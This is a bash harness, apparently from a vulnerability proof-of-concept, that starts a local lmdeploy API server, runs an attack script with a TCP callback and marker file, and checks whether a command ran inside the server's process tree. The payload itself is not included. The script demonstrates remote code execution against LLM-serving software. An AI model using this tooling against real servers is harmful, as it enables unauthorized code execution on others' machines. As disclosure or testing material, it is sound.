#!/usr/bin/env bash
# Start a real lmdeploy server, exploit it, check the result, stop it.
set -euo pipefail
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
cd "$ROOT"

export VENV="${VENV:-$ROOT/.venv}"
export MODEL_DIR="${MODEL_DIR:-$ROOT/.model}"
PORT="${PORT:-23334}"
TARGET="http://127.0.0.1:$PORT"
MARKER="$(mktemp /tmp/lmd_marker.XXXXXX)"
LOG="$ROOT/server.log"

[ -x "$VENV/bin/lmdeploy" ] || { echo "run pocs/setup.sh first"; exit 1; }
[ -x "$VENV/bin/python" ] || { echo "venv missing"; exit 1; }

echo "starting: lmdeploy serve api_server $MODEL_DIR --backend pytorch --server-port $PORT"
"$VENV/bin/lmdeploy" serve api_server "$MODEL_DIR" --backend pytorch \
  --server-name 127.0.0.1 --server-port "$PORT" > "$LOG" 2>&1 &
SERVER_PID=$!
trap 'kill "$SERVER_PID" 2>/dev/null || true; wait "$SERVER_PID" 2>/dev/null || true' EXIT

echo -n "waiting for /health "
ok=0
for _ in $(seq 1 120); do
  if curl -sf "$TARGET/health" >/dev/null 2>&1; then ok=1; break; fi
  if ! kill -0 "$SERVER_PID" 2>/dev/null; then break; fi
  echo -n "."; sleep 2
done
echo
[ "$ok" = 1 ] || { echo "server did not start, log:"; tail -30 "$LOG"; exit 1; }
curl -s "$TARGET/health"; echo

echo
echo "== attack =="
LMD_TARGET="$TARGET" LMD_CALLBACK="tcp://127.0.0.1:5557" LMD_MARKER="$MARKER" \
  "$VENV/bin/python" pocs/attack.py

echo
echo "== result =="
[ -s "$MARKER" ] || { echo "FAIL: marker not written"; exit 1; }
cat "$MARKER"
MPID="$(sed -n 's/^pid=\([0-9]*\).*/\1/p' "$MARKER")"
PARENT="$(ps -o ppid= -p "$MPID" 2>/dev/null | tr -d ' ' || true)"
echo
echo "api_server pid : $SERVER_PID"
echo "marker pid     : $MPID"
echo "parent of pid  : $PARENT"
if [ "$MPID" = "$SERVER_PID" ] || [ "$PARENT" = "$SERVER_PID" ]; then
  echo "PASS: the command ran inside the lmdeploy server process tree"
else
  echo "FAIL: marker pid is not in the server tree"
  exit 1
fi
